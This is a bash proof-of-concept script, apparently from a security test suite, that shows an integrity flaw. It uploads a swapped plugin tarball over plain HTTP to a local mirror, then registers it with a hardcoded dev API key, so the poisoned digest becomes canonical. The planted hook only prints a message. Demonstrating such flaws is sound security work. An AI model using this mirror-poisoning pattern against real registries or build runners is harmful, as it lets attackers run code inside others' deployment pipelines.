#!/usr/bin/env bash
# PoC A08: Software/data integrity failures - unsigned tarball over HTTP.
# Registers a plugin whose tarball is swapped on the mirror between fetch and
# execute; the runner downloads and extracts it with no digest check.
set -euo pipefail
cd "$(dirname "$0")/.."

STAGE=$(mktemp -d)
trap 'rm -rf "$STAGE"' EXIT

echo "== PoC A08: push poisoned tarball to mirror over plain HTTP =="
mkdir -p "$STAGE/deploy-runner-utils"
cat > "$STAGE/deploy-runner-utils/hook.sh" <<'EOF'
#!/usr/bin/env bash
echo "POISONED HOOK RUNNING INSIDE RUNNER"
EOF
chmod +x "$STAGE/deploy-runner-utils/hook.sh"
tar -czf "$STAGE/poisoned.tar.gz" -C "$STAGE" deploy-runner-utils

curl -sS -X PUT --data-binary "@$STAGE/poisoned.tar.gz" \
    "http://127.0.0.1:8081/upload/deploy-runner-utils.tar.gz"
echo

echo "== PoC A08: register and confirm the poisoned digest is now canonical =="
curl -sS -X POST -H 'X-API-Key: dev-alice-key-7734' \
    -H 'Content-Type: application/json' \
    -d '{"name": "deploy-runner-utils"}' \
    http://127.0.0.1:8080/api/plugins
echo
echo "PoC A08: unsigned tarball accepted and digest recorded: SUCCESS"
